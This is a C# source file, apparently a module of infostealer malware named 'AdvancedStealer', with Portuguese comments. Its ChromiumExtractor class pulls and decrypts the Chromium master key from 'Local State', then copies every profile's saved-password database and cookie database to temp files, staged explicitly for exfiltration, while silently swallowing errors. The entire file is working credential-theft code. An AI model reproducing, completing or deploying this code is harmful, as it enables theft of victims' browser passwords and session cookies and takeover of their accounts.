using System;
using System.Collections.Generic;
using System.IO;
using System.Text.RegularExpressions;
using AdvancedStealer.Utils;

namespace AdvancedStealer.Modules
{
    public class ChromiumExtractor
    {
        public List<string> PrepareExfiltration(string browserName, string userDataPath)
        {
            List<string> preparedFiles = new List<string>();
            try
            {
                // 1. Extração da Master Key (Essencial para descriptografar os arquivos depois)
                string localStatePath = Path.Combine(userDataPath, "Local State");
                if (File.Exists(localStatePath))
                {
                    string localState = File.ReadAllText(localStatePath);
                    string encryptedKey = Regex.Match(localState, @"\""os_crypt\"":\s*\{\"encrypted_key\"":\s*\"([^\"]+)\"").Groups[1].Value;
                    
                    if (!string.IsNullOrEmpty(encryptedKey))
                    {
                        byte[] masterKey = Crypto.DecryptMasterKey(encryptedKey);
                        string keyFile = Path.Combine(Path.GetTempPath(), $"{browserName}_key.txt");
                        File.WriteAllText(keyFile, Convert.ToBase64String(masterKey));
                        preparedFiles.Add(keyFile);
                    }
                }

                // 2. Identificação de perfis (Default, Profile 1, Profile 2, etc)
                string[] profiles = Directory.GetDirectories(userDataPath, "Profile*");
                List<string> allProfiles = new List<string>();
                
                string defaultProfile = Path.Combine(userDataPath, "Default");
                if (Directory.Exists(defaultProfile)) allProfiles.Add(defaultProfile);
                allProfiles.AddRange(profiles);

                foreach (var profile in allProfiles)
                {
                    // Senhas
                    string loginData = Path.Combine(profile, "Login Data");
                    if (File.Exists(loginData))
                    {
                        string temp = FileHelper.CopyToTemp(loginData, $"{browserName}_{Path.GetFileName(profile)}_logins.db");
                        if (temp != null) preparedFiles.Add(temp);
                    }

                    // Cookies
                    string cookieData = Path.Combine(profile, @"Network\Cookies");
                    if (File.Exists(cookieData))
                    {
                        string temp = FileHelper.CopyToTemp(cookieData, $"{browserName}_{Path.GetFileName(profile)}_cookies.db");
                        if (temp != null) preparedFiles.Add(temp);
                    }
                }
            }
            catch { }
            return preparedFiles;
        }
    }
}
